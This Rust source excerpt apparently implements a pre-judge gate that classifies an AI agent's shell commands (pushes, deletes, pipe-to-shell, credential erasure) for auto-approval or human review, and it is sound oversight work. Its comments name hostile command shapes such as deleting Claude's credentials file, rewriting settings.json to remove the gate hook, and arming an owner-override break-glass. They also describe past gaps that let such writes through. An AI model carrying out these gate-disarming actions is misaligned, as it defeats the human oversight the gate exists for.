        // stdout, no execution of fetched content; a pipe into a literal
        // parse-only python is PROCESSING, not execution) is auto-approvable
        // with a facts receipt. Pipe-to-`sh`/bare interpreter, third-party
        // hosts, redirects/compounds/overrides all REFUSE (`None`) → today's
        // behaviour: the first-party pipe stays needs-judgement (reviewer in
        // assisted / auto in full_auto), the third-party stays mandatory-review.
        // NEVER relaxes a catastrophe or the mandatory-review floor.
        let read_only_fetch = bash_command(ctx).and_then(|c| {
            owlka_classifier::patterns::read_only_first_party_fetch(c)
        });
        let read_only_fetch_receipt = if bucket != PreJudgeBucket::AutoDecline
            && verdict.tier != Tier::T2
            && !cmd_catastrophe
            && !mandatory_review
            && !verdict.safety_net
        {
            read_only_fetch.as_ref().map(read_only_fetch_receipt)
        } else {
            None
        };
        let bucket = if read_only_fetch_receipt.is_some() {
            PreJudgeBucket::AutoApprove
        } else {
            bucket
        };

        let restore_view = restore
            .as_ref()
            .map(|r| RestoreStakes { restore: r, probe: restore_probe.as_ref() });
        // Delete (`rm`) computed facts (buglog GC-8 — the J-8 mirror the delete class never got: an `rm
        // -rf`-class card that named NO folder, repeated the class label, and read as filler). FACTS ONLY —
        // the bucket is untouched (an absolute real-path wipe still cards in every mode; a relative delete
        // still reaches the reviewer leg). The dir-finder uses the SAME acceptance predicate as the parse
        // (the wrong-directory J-8 class), stopping at the `rm` word (a delete has no `git -C`-style dir
        // flag, so the effective cwd is purely the cd chain).
        let delete = exec.and_then(parse_delete_anywhere);
        let delete_dir = match (exec, delete.as_ref()) {
            (Some(cmd), Some(_)) => {
                effective_git_cwd_for(cmd, &ctx.cwd, |s| parse_delete(s).is_some(), DELETE_STOPS)
            }
            _ => None,
        };
        let delete_probe = match (delete_dir.as_ref(), delete.as_ref()) {
            (Some(dir), Some(d)) => probe_delete(dir, d),
            _ => None,
        };
        let delete_view = delete
            .as_ref()
            .map(|d| DeleteStakes { delete: d, probe: delete_probe.as_ref() });
        let resolved_action = resolve_action(
            ctx,
            &verdict,
            push_view.as_ref(),
            merge,
            local_git_only,
            pipe_for_prose,
            restore_view.as_ref(),
            delete_view.as_ref(),
            script_write.as_ref(),
            gh_branch_delete_view,
            scary_hint.as_deref(),
        );
        let concrete_stakes = concrete_stakes(
            ctx,
            &verdict,
            push_view.as_ref(),
            bucket,
            merge,
            local_git_only,
            pipe_for_prose,
            restore_view.as_ref(),
            delete_view.as_ref(),
            script_write.as_ref(),
            gh_branch_delete_view,
            scary_hint.as_deref(),
        );

        // 6. Reversibility verdict — moved below the DECIDER4 override (step 9),
        //    since the badge must be computed against the FINAL bucket, not this
        //    (possibly stale) intermediate one. See the note there.

        // 7. FULL-AUTO THRESHOLD catastrophe-card flag: a CARD-class catastrophe keeps carding even under
        //    full_auto (never silently auto-approved). Two sources, OR'd:
        //    (a) the deterministic COMMAND predicate (publish/make-public + gist,
        //        secret exfil, printer estop/FIRMWARE_RESTART, supply-chain
        //        pipe-to-shell, disk-wipe of a real path); and
        //    (b) The GIT-shaped UNCERTAIN catastrophes this pre-judge itself fails safe to "card" because it
        //        cannot PROVE them safe — a force-push it cannot prove targets a non-default branch, or a
        //        first/new-remote push that could DISCLOSE private code (the security rule: the user decides).
        //        These are the user's force-push-to-protected (#3) and publish (#1) categories in their
        //        unprovable forms; without this they would slip through the full_auto middle as a silent
        //        auto-approve (the pre- judge's reviewer/card backstop is removed for full_auto). A branch
        //        DELETE is excluded — the user lists branch deletes as auto-approve.
        // (`cmd_catastrophe` computed above, before the prose step.) BUG A FIX: key the GIT-shaped
        // catastrophe off the COMMAND (does it force / could it disclose), NEVER off whether the read-only
        // git probe happened to succeed. The OLD predicate flagged ANY non-delete push that reached
        // NeedsJudgement — so an ordinary `git push` whose git state simply could not be read (probe → None)
        // was wrongly classed catastrophe and carded even under full_auto (symptom: "this repository's git
        // state could not be read … not safe to run"). A plain (non-force) push PROVABLY cannot rewrite
        // history (git refuses a non-fast-forward), so an unreadable-probe plain push is NOT a catastrophe:
        // it must land in NeedsJudgement and auto-approve under full_auto. Only two git-shaped pushes stay
        // catastrophe-card:
        //   * an unprovable FORCE-push (the command itself carries --force/-f or a
        //     `+refspec`) we could not prove targets a non-default branch (→
        //     NeedsJudgement); and
        //   * a possible-DISCLOSURE plain push — the probe SUCCEEDED and found NO established upstream (a
        //     first/new-remote push that could publish private code; the security rule: the user decides). A probe
        //     FAILURE is NOT a disclosure signal.
        // A branch DELETE is excluded (lists branch deletes as auto-approve).
        let git_uncertain_catastrophe = push.as_ref().map_or(false, |p| {
            if bucket != PreJudgeBucket::NeedsJudgement || p.delete {
                return false;
            }
            if p.force {
                return true;
            }
            // A push to a LITERAL URL/path is a possible disclosure from the COMMAND alone — it needs no probe
            // (J-8 hardening: the probe now also fails when the effective dir is unresolvable, and that must not
            // silently un-flag a URL push under full_auto).
            if p.targets_url {
                return true;
            }
            // A multi-push compound spanning DIFFERENT remotes, or an EXPLICIT
            // non-default remote whose establishment could not be verified
            // (probe unavailable — e.g. unresolvable effective dir): the
            // disclosure question is open → stays card-class. A bare
            // `git push` / `git push origin` with a failed probe does NOT trip
            // this (FIX A2's ordinary-push rule is preserved).
            if p.remote_mismatch {
                return true;
            }
            if probe.is_none() && p.remote_arg.as_deref().is_some_and(|r| r != "origin") {
                return true;
            }
            // DISCLOSURE catastrophe ONLY when the push targets a NEW / unknown remote NAME or a literal URL
            // (could publish private code to a new repo). A first push of a new branch to an ESTABLISHED remote
            // is NOT a disclosure — it auto-approves in `decide_bucket` and never reaches here (bucket!=
            // NeedsJudgement). A probe FAILURE (`None`) is NOT a disclosure signal → not a catastrophe (FIX A2).
            probe.as_ref().map_or(false, |pr| !remote_established(p, pr))
        });
        let catastrophe_card = cmd_catastrophe || git_uncertain_catastrophe;

        // 8. MANDATORY-REVIEWER class: the third-party download-and-run — plain pipe-to-shell whose fetch is
        //    not provably first-party. De-listed from the fixed catastrophe set the same day; instead the
        //    reviewer leg judges it in EVERY mode (assisted AND full_auto) on likelihood, approving
        //    likely-safe silently and carding only genuinely suspicious/ambiguous cases. DERIVED from the
        //    `pipe` facts ALREADY computed above (obfuscated + first_party) rather than re-calling the
        //    classifier predicate — that would re-sanitize the command and re-run the first-party URL parse a
        //    third time on the hot gate path. By construction this equals
        //    `owlka_classifier::patterns::is_mandatory_review_command` (plain match, not obfuscated, not
        //    first-party); the classifier predicate stays the canonical shared definition for the
        //    reviewer-less gate-hook path + the conformance tests. (`mandatory_review` is computed once at
        //    the reversibility-override step above and reused here.)

        // The decisions-feed receipt for a deterministic AutoApprove: the PROVEN-merged branch delete
        // (branch, merged-into, recreatable-from tip sha) or the read-only first-party fetch. Both state the
        // actual computed facts in plain English.
        let auto_approve_receipt = if merged_branch_delete_routing
            && bucket == PreJudgeBucket::AutoApprove
        {
            branch_delete.as_ref().and_then(branch_delete_receipt)
        } else {
            read_only_fetch_receipt.clone()
        };

        // PROVEN NO-OP: only when the delete IS the whole command (literal targets, confirmed cwd, no
        // compound/redirect) AND every target was proven absent by the read-only probe. STRICT — any
        // uncertainty leaves this `None` and today's behaviour stands.
        let proven_noop = match (delete.as_ref(), delete_dir.as_ref(), delete_probe.as_ref()) {
            (Some(d), Some(dir), Some(p))
                if exec
                    .map(|c| delete_is_whole_command(c, &ctx.cwd))
                    .unwrap_or(false) =>
            {
                proven_noop_delete(d, dir, p).map(|(deny_reason, receipt)| {
                    owlka_approval_contract::ProvenNoop {
                        deny_reason,
                        receipt,
                    }
                })
            }
            _ => None,
        };

        // ── UNREADABLE IRREVERSIBLE DELETE → REFUSE (audit §5.6) ──
        // A recursive `rm` whose target Owlka cannot name is REFUSED, not carded.
        // See `git_delete::unreadable_irreversible_delete` for the live card that
        // forced this and the exact scoping, and `ComputedFacts::
        // unreadable_destructive` for why this is a FACT rather than a bucket
        // override here (a per-segment re-judge of a compound loses the variable
        // map and would leak a false refusal into the compound's card prose —
        // measured, five tests). The pipeline judge acts on it.
        let unreadable_destructive = delete
            .as_ref()
            .and_then(|d| unreadable_irreversible_delete(d, delete_probe.as_ref()));

        // SYSTEMIC-DEFECT FLAG: a cross-naming mismatch the branch-delete probe positively found (repo
        // default is `master`, not `main`, so a `main`-assuming check would silently fail). Surfaced on the
        // facts so it rides the card AND the decisions feed; never lost.
        let system_flag = branch_delete
            .as_ref()
            .and_then(branch_delete_system_flag);

        // ── DECIDER4 WIRING ──────────────────────────────────────
        // `owlka-decider4::decide` — the four-question decider (the card bar §1
        // as a conjunction) — now OWNS the split between AutoApprove and
        // NeedsJudgement everywhere except a CONFIRMED catastrophe. Mapping, per
        // the wiring brief:
        //   * `bucket == AutoDecline` here (this pre-judge's OWN T2 / positively-
        //     known-default-branch force-push detection, computed above) is a
        //     confirmed catastrophe and is NEVER relaxed — decider4 is not even
        //     consulted.
        //   * otherwise, `Ruling.card == false` -> AutoApprove.
        //   * otherwise, `Ruling.card == true` -> NeedsJudgement (the reviewer
        //     leg decides; this is never mapped straight to a card).
        //
        // `catastrophe_card` / `safety_net` / `mandatory_review` are computed
        // independently ABOVE from the classifier's verdict and the git/delete
        // probes and are UNCHANGED by this override — BUT they must additionally
        // gate the bucket itself here, never just be trusted to `judge`'s floors:
        // this file's own pre-existing rule (see the reflog-reversible override
        // above) is "never hand a safety-net action an AutoApprove bucket:
        // the bucket ALSO drives the decisions-feed receipt, and 'auto-approved,
        // reversible' is a lie about a gate-disarming write" — and, found while
        // wiring this in, `examples/owlka-gate1-hook/main.rs`'s STANDARD-MODE
        // wrapper (`is_standard_mode()`) reads `PreJudgeBucket` DIRECTLY, with NO
        // call to `owlka_approval_pipeline::judge` and therefore no floor check
        // at all — confirmed by `conformance::safety_1_gate_governing_actions_
        // card_in_every_mode`, whose case (e) failed exactly this way before this
        // guard was added (`/Library/LaunchAgents/*.plist`, the isolated
        // `com.owlka.desktop.gate1` config dir, and the compiled sidecar binary
        // are outside decider4's own narrower `is_live_guard_wiring` set). So a
        // floor fact being true is decided HERE, never left to decider4's opinion
        // of the same command, whatever decider4's own coverage of that shape is.
        let safety_net = matches!(
            verdict.safety_net_class,
            owlka_classifier::classifier::SafetyNetClass::GateGoverning
        );
        let floored = catastrophe_card || safety_net || mandatory_review;
        let decider4_ruling = if bucket == PreJudgeBucket::AutoDecline || floored {
            None
        } else {
            Some(owlka_decider4::decide(ctx))
        };
        // THE FIXED CATASTROPHE LIST — see `ComputedFacts::is_fixed_catastrophe`'s doc for the full incident
        // and the exact seven members. SEVEN MEMBERS, EIGHT DETECTORS, and that is deliberate (checked
        // against #1023): member 4, "destroying the only copy, credential erase included", is the UNION of
        // decider4's `OnlyCopyDestruction` and the classifier's `is_credential_destruction` (see "CREDENTIAL
        // ERASE" below). Counting the terms of the expression below gives eight; counting classes gives the
        // spec's seven. Computed UNCONDITIONALLY, unlike `decider4_ruling` above (deliberately `None` when
        // floored): the pipeline needs to know whether a FLOORED action is one of the seven precisely to
        // decide whether a reviewer Approve may still win over that floor, so this fact must be knowable for
        // exactly the actions `decider4_ruling` is `None` for. Reuses the already-computed ruling when one
        // exists rather than calling decider4 twice for one action.
        //
        // The SEVENTH member — clearing the bare MASTER kill switch — is not an
        // `owlka_decider4::Effect` at all. It is checked separately via
        // `owlka_classifier::classifier::is_master_kill_switch_clear`, the SAME
        // predicate the classifier's own deterministic safety-net floor uses,
        // because the kill-switch rule is a standing, named HARD rule ("Claude
        // NEVER trips or clears the MASTER switch on its own initiative") and
        // not a decider4-modelled effect.
        //
        // CREDENTIAL ERASE IS ALSO CHECKED SEPARATELY (found live): decider4's `OnlyCopyDestruction` effect
        // did NOT recognise `rm -f $HOME/.claude/.credentials.json`, and a bare
        // `credential_destruction_requires_card` call (with no interpreter- delete translation) did not
        // recognise the Python re-entry form (`python3 -c "...os.remove(...)..."`) either — its own resolver,
        // and a raw-text-only predicate, do not cover every shape
        // `owlka_classifier::classifier::is_credential_destruction` already does (`$HOME`-relative paths,
        // `security delete-*`, `shred`, `unlink`, a `sudo`/compound wrapper, AND the Python/Perl/Ruby/JS
        // interpreter re-entry). That wrapper is a thin layer over the SAME predicate already ORed into
        // `catastrophe_card`/`safety_net` themselves (see its own doc), so using it here too means "is this
        // credential erase" is answered identically wherever it is asked, rather than by two detectors that
        // can disagree. `Effect:: OnlyCopyDestruction` is kept in the match above as well — it is a wider
        // decider4 concept (a git-untracked-file destruction) that can still name credential-shaped cases the
        // classifier predicate does not; the two are a union, never a replacement of each other.
        let decider4_effect =
            decider4_ruling.as_ref().map_or_else(|| owlka_decider4::decide(ctx).effect, |r| r.effect);
        // PHYSICAL STOP IS A CLAIM ABOUT A RUNNING PRINT, SO ASK THE PRINTER. See `printer_state`'s module
        // doc: a restart of a printer that is already shut down or idle stops nothing, and keeping it on the
        // fixed list discarded two reviewer Approves and sent the user the "AI check failed" cards. Only a
        // positive, read-only "not printing" answer from a LAN printer lifts the member; anything else keeps
        // it.
        let physical_stop_moot = if matches!(decider4_effect, Some(owlka_decider4::Effect::PhysicalStop)) {
            bash_command(ctx).and_then(printer_state::physical_stop_is_moot)
        } else {
            None
        };
        let is_fixed_catastrophe = (matches!(decider4_effect, Some(owlka_decider4::Effect::PhysicalStop))
            && physical_stop_moot.is_none())
            || matches!(
            decider4_effect,
            Some(
                owlka_decider4::Effect::SharedRefRewrite
                    | owlka_decider4::Effect::SecretEgress
                    | owlka_decider4::Effect::OnlyCopyDestruction
                    | owlka_decider4::Effect::RationedSpend
                    | owlka_decider4::Effect::RepositoryDeletion
            )
        ) || bash_command(ctx).is_some_and(|c| {
            owlka_classifier::classifier::is_master_kill_switch_clear(c)
                || owlka_classifier::classifier::is_credential_destruction(c)
        });
        // THE MONEY FLOOR, AS A FACT — see `ComputedFacts::is_money_spend`'s doc. Reuses `decider4_effect`
        // above rather than calling decider4 a third time for one action.
        let is_money_spend = matches!(decider4_effect, Some(owlka_decider4::Effect::MoneySpend));
        let bucket = if bucket == PreJudgeBucket::AutoDecline {
            bucket
        } else if floored {
            PreJudgeBucket::NeedsJudgement
        } else {
            match &decider4_ruling {
                Some(r) if r.card => PreJudgeBucket::NeedsJudgement,
                _ => PreJudgeBucket::AutoApprove,
            }
        };
        // ONLY-COPY DELETE → DANGER SIGNAL. decider4 sending an action to the reviewer is not enough on its
        // own: the reviewer's no-signal shortcut (`owlka_approval_reviewer::has_danger_signal`) approves
        // anything with no flag WITHOUT running a leg. So `rm ~/Documents/notes.txt` (an untracked file
        // outside any git repo, the only copy) reached the reviewer and was approved unread, the same shape
        // the disk-erase gap of #1118 had. When decider4 has positively identified `OnlyCopyDestruction` and
        // nothing else hinted, its finding becomes the hint, so the reviewer actually reads it.
        //
        // THIS MAKES THE REVIEWER READ IT, IT DOES NOT CARD IT. Routing is
        // unchanged (the bucket is already NeedsJudgement); the reviewer's
        // verdict decides, Approve runs it. And it inherits decider4's own
        // exclusions: a path tracked in git, a build output or cache
        // (`is_rebuildable`), a temp path (`is_scratch`), a path that does not
        // exist, or a delete the owner asked for by name never reaches here,
        // because decider4 does not card those.
        let scary_hint = scary_hint.or_else(|| match &decider4_ruling {
            // BASH ONLY. decider4 also names an Edit/Write of an existing file
            // outside git `OnlyCopyDestruction` (an overwrite of the only
            // copy). Those are routine and treated as reversible everywhere
            // else; flagging them would spawn a reviewer leg on every edit of a
            // note or config file, and the hint ("deletes a file") would be
            // false for them. Caught by the independent reviewer of #1119.
            Some(r)
                if r.card
                    && bash_command(ctx).is_some()
                    && matches!(r.effect, Some(owlka_decider4::Effect::OnlyCopyDestruction)) =>
            {
                Some(ONLY_COPY_DELETE_HINT.to_string())
            }
            _ => None,
        });
        // When decider4 raises a card the rest of this function's prose would
        // NOT have raised (the bucket above was AutoApprove before this
        // override applied), its own concern IS the reason this needs a human —
        // state it, rather than showing the "routine"/"safe to run" stakes text
        // the earlier pass computed. A card that cannot state a concrete concern
        // has no business existing (the card bar §4); the reviewer's own findings
        // still ground the CARD's final prose on top of this (`owlka_approval_
        // pipeline::decide_traced`'s `card_findings`), so this is the
        // deterministic floor text, not the last word.
        let (resolved_action, concrete_stakes) = match &decider4_ruling {
            Some(r) if r.card => (
                resolved_action,
                match r.effect {
                    Some(e) => e.concern().to_string(),
                    None => r.why.clone(),
                },
            ),
            _ => (resolved_action, concrete_stakes),
        };
        // The printer's own answer rides with the stakes, so the reviewer and any
        // card read the checked fact rather than the text-only "mid-print" claim.
        let concrete_stakes = match &physical_stop_moot {
            Some(why) => format!("{concrete_stakes}\n\n{why}"),
            None => concrete_stakes,
        };
        // 9b. Reversibility verdict (step 6, deferred to here): the badge must agree with the FINAL bucket —
        // never claim "Safe"/reversible for something that is actually going to a human, or vice versa. A
        // parsed delete op forces reversible=false (a plain `rm` bypasses the Trash); a reflog-reversible
        // rewind gets an honest git-recovery basis instead of the generic "read-only or can be undone" line.
        let reversibility = reversibility(
            bucket,
            push.as_ref(),
            delete.as_ref(),
            reflog_reversible,
            if merged_branch_delete_routing {
                branch_delete.as_ref()
            } else {
                None
            },
        );

        let facts = ComputedFacts {
            reversibility,
            git,
            scary_hint,
            resolved_action,
            concrete_stakes,
            catastrophe_card,
            mandatory_review,
            // SAFETY-LAYER FLOOR (P0). The classifier's SAFETY-NET verdict is carried forward as a FACT so the
            // pipeline judge can floor on it in every mode. Before this it died here: the tier was mapped to a
            // bucket and the flag discarded, so a write to `~/.claude/settings.json` (removing the gate hook) or
            // a `touch ~/.claude/owner_override` (arming 24h of break-glass) auto-approved with no card. No mode,
            // trust or reversibility softening is applied — the whole point of the §4 net is that it is not
            // judged.
            //
            // GATE-GOVERNING ONLY. The PROVENANCE rows (untrusted-workspace
            // exec/write) are deliberately excluded: workspace trust is still the
            // location stand-in `TRUSTED_ROOTS` = `~/code` + `~/.claude`, so
            // flooring them would card every ordinary absolute-path file write on
            // a customer Mac. See `owlka_classifier::classifier::SafetyNetClass`
            // for the reasoning and the concrete reopen trigger.
            safety_net: matches!(
                verdict.safety_net_class,
                owlka_classifier::classifier::SafetyNetClass::GateGoverning
            ),
            // SOURCE-IN-A-WORKING-COPY. Carried as its own fact so the pipeline can auto-run it in full auto (one
            // revert undoes it) while keeping today's assisted card. See the field docs on `ComputedFacts`.
            safety_net_source: matches!(
                verdict.safety_net_class,
                owlka_classifier::classifier::SafetyNetClass::GateGoverningSource
            ),
            is_fixed_catastrophe,
            is_money_spend,
            // Attached by the gate hook through the pipeline (it holds the
            // declared list and reads the customer's own words); the pre-judge
            // reads no files for it and never sets it.
            connector_send: None,
            auto_approve_receipt,
            proven_noop,
            unreadable_destructive,
            system_flag,
            // The investigator anchors at the action's EFFECTIVE directory: the
            // push's when a push is present (unchanged), else the rewind op's,
            // else the delete op's.
            action_dir: git_dir
                .as_ref()
                .or(restore_dir.as_ref())
                .or(delete_dir.as_ref())
                .map(|p| p.to_string_lossy().into_owned()),
        };
        (facts, bucket)
    }
}

// ── Bucket decision ──────────────────────────────────────────────────────────

/// Map a classifier VERDICT to a bucket: T1 → AutoApprove (safe/reversible),
/// T2 → AutoDecline (catastrophe), T3/T4 → NeedsJudgement (the ambiguous middle
/// the reviewer leg decides).
///
/// TAKES THE WHOLE VERDICT ON PURPOSE. It used to take a bare `Tier`, and that signature is precisely
/// how the `safety_net` flag was lost: the classifier had set it since the field was introduced, its
/// own doc comment said "the `safety_net` flag is what the hook keys on", and the gate path simply
/// never saw it, because the only thing crossing this boundary was an integer-ish tier. A `Write` to
/// `~/.claude/settings.json` therefore auto-approved with no card in BOTH modes for as long as the
/// field existed. Passing the whole verdict makes that class of loss STRUCTURAL rather than a review
/// responsibility: a new verdict field is now in scope here by construction, and the compiler carries
/// it to every call site. Do not "simplify" this back to a tier.
fn base_bucket(verdict: &owlka_classifier::classifier::Verdict) -> PreJudgeBucket {
    match verdict.tier {
        Tier::T1 => PreJudgeBucket::AutoApprove,
        Tier::T2 => PreJudgeBucket::AutoDecline,
        Tier::T3 | Tier::T4 => PreJudgeBucket::NeedsJudgement,
    }
}

/// The bucket, with the git-aware force-push override layered on the base map.
///
/// FORCE-PUSH (the one place reversibility needs live git facts):
///   * base tier T2 (catastrophe — e.g. the command literally names main/master)
///     → AutoDecline, ALWAYS. A T2 catastrophe is never relaxed.
///   * target branch is POSITIVELY the default branch (probe succeeded AND the
///     default was positively determined AND it equals the target) → AutoDecline
///     (the confirmed catastrophe).
///   * git probe failed (`None`), OR the default branch cannot be positively
///     determined → NeedsJudgement. Uncertain is not catastrophic: the customer
///     is ASKED (card), not hard-blocked.
///   * target is positively a NON-default branch, the push is a clean
///     fast-forward (nothing on the server would be lost) AND it uses
///     `--force-with-lease` (and we are pushing the CURRENT branch, so our
///     ahead/behind facts are valid) → AutoApprove.
///   * otherwise (non-default but not a clean lease-protected ff) → NeedsJudgement.
fn decide_bucket(
    verdict: &owlka_classifier::classifier::Verdict,
    push: Option<&GitPush>,
    probe: Option<&GitProbe>,
    merge: Option<MergeKind>,
    merged_branch_delete: bool,
) -> PreJudgeBucket {
    let Some(push) = push else {
        // NON-PUSH. A reversible merge (gh pr merge / git merge — a single clean command) only combines
        // existing commits and is undoable by reverting the merge → AutoApprove (T4-1), UNLESS the base
        // classifier flagged a catastrophe (never relaxed). Routine internal/customer merges must not card
        // (FIX-3).
        if merge.is_some() && verdict.tier != Tier::T2 {
            return PreJudgeBucket::AutoApprove;
        }
        // The gh-api shape of the PROVEN-merged branch delete: record-only/reversible — every commit on the
        // branch is already in the default branch and the ref is recreatable from its tip sha → AutoApprove
        // (T4-1). Never relaxes a T2 catastrophe.
        if merged_branch_delete && verdict.tier != Tier::T2 {
            return PreJudgeBucket::AutoApprove;
        }
        return base_bucket(verdict);
    };
    if !push.force {
        // A literal-catastrophe plain push is never relaxed.
        if verdict.tier == Tier::T2 {
            return PreJudgeBucket::AutoDecline;
        }
        // A branch DELETE is not an additive push — it removes a remote ref and may orphan server-only work.
        // Route to judgement — EXCEPT the PROVEN-merged delete: the local probe proved the branch tip is an
        // ancestor of the default branch, so removing the ref is record-only and recreatable from its tip sha
        // → AutoApprove (T4-1). Anything not proven (no local ref, no default branch, suspect parse) keeps
        // carding.
        if push.delete {
            if merged_branch_delete {
                return PreJudgeBucket::AutoApprove;
            }
            return base_bucket(verdict);
        }
        // A plain (non-force) push only ADDS commits to an EXISTING upstream branch (git refuses a
        // non-fast-forward, so nothing already there is overwritten) → reversible → AutoApprove (T4-1). But
        // auto-approve ONLY when git CONFIRMS an established upstream and nothing the server would lose: a
        // FIRST push / new or unknown remote (no upstream) is a possible DISCLOSURE (publishing private code
        // — the security rule: the user decides), so on doubt we fail safe to the reviewer/card, never
        // auto-approve. An ordinary push of your own already-tracked branch does not card (FIX-3).
        if let Some(probe) = probe {
            // A plain push to an ALREADY-ESTABLISHED remote (the default `origin`, or a named remote that exists
            // in `git remote`) only ADDS commits — git refuses a non-fast-forward, so nothing already there is
            // overwritten → reversible → AutoApprove, whether the branch is BRAND-NEW (no upstream yet) or
            // already tracked. The old code keyed this off the BRANCH's upstream, so it (a) carded every first
            // push of a new branch and (b) would auto-approve a tracked branch even when the command targeted a
            // DIFFERENT remote/URL. Keying off the target REMOTE fixes both: a first push to a NEW / unknown
            // remote NAME or a literal URL could DISCLOSE private code to a new repo (the security rule: the user
            // decides) → falls through to judgement/card. `!remote_only_lost()` keeps a behind-its-upstream
            // branch off the auto path (FIX A2). `!refspec_suspect`: a refspec whose target token could not be
            // parsed as a valid ref means the push's real target is unknown — never auto-approve on a parse we do
            // not trust.
            if remote_established(push, probe) && !probe.remote_only_lost() && !push.refspec_suspect
            {
                return PreJudgeBucket::AutoApprove;
            }
        }
        return base_bucket(verdict);
    }

    // FORCE-PUSH. A literal-catastrophe (T2) force-push is never relaxed.
    if verdict.tier == Tier::T2 {
        return PreJudgeBucket::AutoDecline;
    }

    // A force-push whose refspec could NOT be parsed has an UNKNOWN target: uncertain is not catastrophic
    // (ASK, don't hard-block on the current branch's identity) and never provably safe (no auto-approve)
    // → judged. Without this, a suspect refspec fell back to the CURRENT branch and a force-push actually
    // targeting a feature branch could hard-decline with fictional "main branch" stakes (triple-review
    // finding).
    if push.refspec_suspect {
        return PreJudgeBucket::NeedsJudgement;
    }

    // Cannot read git state at all → cannot prove the target is safe, but cannot
    // prove it is the default branch either. Uncertain is not catastrophic → ASK
    // the customer (card), don't hard-block.
    let Some(probe) = probe else {
        return PreJudgeBucket::NeedsJudgement;
    };

    let effective_target = push
        .explicit_branch
        .as_deref()
        .unwrap_or(&probe.current_branch);

    // The default branch must be POSITIVELY determined to call this a catastrophe.
    // If it cannot be, we are uncertain → card, not block.
    let Some(default_branch) = probe.default_branch.as_deref() else {
        return PreJudgeBucket::NeedsJudgement;
    };

    if effective_target == default_branch {
        // Target IS positively the default / main / master branch. This is the
        // confirmed catastrophe → AutoDecline.
        return PreJudgeBucket::AutoDecline;
    }

    // Positively a non-default branch. Auto-approve ONLY the provably-safe case:
    // a clean fast-forward with lease where nothing is lost, and where our
    // ahead/behind facts are valid (we are pushing the current branch —
    // `facts_valid_for` also rejects a suspect refspec, shared with the stakes).
    let clean_ff = probe.upstream_known && probe.behind == 0;
    if push.lease && clean_ff && push.facts_valid_for(probe) && !probe.remote_only_lost() {
        return PreJudgeBucket::AutoApprove;
    }

    // Non-default, but not a provably-safe lease-protected fast-forward → judge.
    PreJudgeBucket::NeedsJudgement
}

// ── Reversibility verdict ────────────────────────────────────────────────────

fn reversibility(
    bucket: PreJudgeBucket,
    push: Option<&GitPush>,
    delete: Option<&GitDelete>,
    reflog_reversible: bool,
    merged_branch_delete: Option<&BranchDeleteProbe>,
) -> Reversibility {
    // A PROVEN-merged remote-branch delete: the honest basis names the actual recovery — every change
    // already in the default branch, the ref recreatable from its tip sha. Only passed in when the
    // routing upgrade fired, so it can never claim reversibility for an unproven delete.
    if bucket == PreJudgeBucket::AutoApprove {
        if let Some(basis) = merged_branch_delete.and_then(branch_delete_reversibility_basis) {
            return Reversibility { reversible: true, basis };
        }
    }
    // A plain `rm`/recursive delete ALWAYS bypasses the Trash — even a git-tracked
    // target is a destructive action, not a "read-only or revert-with-one-command"
    // reversible one (T4-1). So a delete is NEVER computed-reversible, regardless of
    // the bucket the classifier assigned it. This makes `risk_label` read Careful
    // for a delete even when a coarse classifier arm auto-approved it (e.g. a glob
    // or `$VAR` target) — the fix for the GC-8 "Safe on an irreversible delete"
    // mislabel at the reversibility source, not just the badge helper.
    if delete.is_some() {
        return Reversibility {
            reversible: false,
            basis: "This deletes files, which bypasses the Trash and cannot be reliably undone.".to_string(),
        };
    }
    // A reflog/standard-recovery git op (a rewind/reset confirmed in a repo, a branch delete, a stash op,
    // a plain rebase) — the HONEST basis names git's own recovery, rather than the generic auto-approve
    // line.
    if reflog_reversible {
        return Reversibility {
            reversible: true,
            basis: "This is a local git change git can restore from its history log (reflog), so it can be undone.".to_string(),
        };
    }
    match bucket {
        PreJudgeBucket::AutoApprove => {
            if push.is_some() {
                Reversibility {
                    reversible: true,
                    basis: "This only adds your commits to the server copy; nothing already there is overwritten.".to_string(),
                }
            } else {
                Reversibility {
                    reversible: true,
                    basis: "This is read-only or can be undone, so it is safe to run automatically.".to_string(),
                }
            }
        }
        PreJudgeBucket::AutoDecline => {
            // A force-push only reaches AutoDecline when it is the confirmed
            // catastrophe (the positively-known default/main/master branch, or a
            // literal-main T2). An unverifiable force-push now cards, not declines.
            let basis = if push.is_some() {
                "This would force-overwrite the main branch and could permanently erase commits saved nowhere else."
            } else {
                "This cannot be undone."
            };
            Reversibility {
                reversible: false,
                basis: basis.to_string(),
            }
        }
        PreJudgeBucket::NeedsJudgement => Reversibility {
            reversible: false,
            basis: "Whether this can be safely undone needs a closer look.".to_string(),
        },
    }
}

// ── Risk label (derived from COMPUTED facts, never a static class string) ─────

/// The plain-English risk badge a card carries. Historically the "Safe / Careful" badge was keyed off
/// a STATIC class string, so an irreversible `rm -rf` could show green "Safe" (buglog GC-8, the exact
/// mislabel the user caught). This enum is derived ONLY from the pre-judge's COMPUTED facts
/// (reversibility + catastrophe class), so the badge can never contradict the stakes: a wipe that the
/// pre-judge could not prove reversible is `Careful`, never `Safe`.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum RiskLabel {
    /// Read-only or provably reversible → the green "Safe" badge is EARNED.
    Safe,
    /// Not provably reversible (an irreversible delete, a Trash-bypassing wipe, a
    /// force-push, or any unjudged middle) or a fixed catastrophe class → "Careful".
    Careful,
}

impl RiskLabel {
    /// The customer-facing label shown on the card badge.
    pub fn as_str(self) -> &'static str {
        match self {
            RiskLabel::Safe => "Safe",
            RiskLabel::Careful => "Careful",
        }
    }

    /// True only for the earned-Safe badge.
    pub fn is_safe(self) -> bool {
        matches!(self, RiskLabel::Safe)
    }
}

/// Derive the card's risk label from the pre-judge's COMPUTED facts — the fix for
/// GC-8's "Safe" on an irreversible delete. "Safe" is EARNED, not defaulted: it
/// requires a computed-reversible, non-catastrophe action (a read, or something
/// that can be undone with a single revert). Everything the pre-judge could not
/// prove reversible — an irreversible delete, a not-recoverable / Trash-bypassing
/// wipe, a force-push, or the unjudged middle — reads "Careful". This replaces the
/// static class-string label that let a `rm -rf <folder>` badge green.
pub fn risk_label(facts: &ComputedFacts) -> RiskLabel {
    if facts.reversibility.reversible && !facts.catastrophe_card {
        RiskLabel::Safe
    } else {
        RiskLabel::Careful
    }
}

// Every test binary runs against a throwaway $HOME, never the real one (see owlka-test-home).
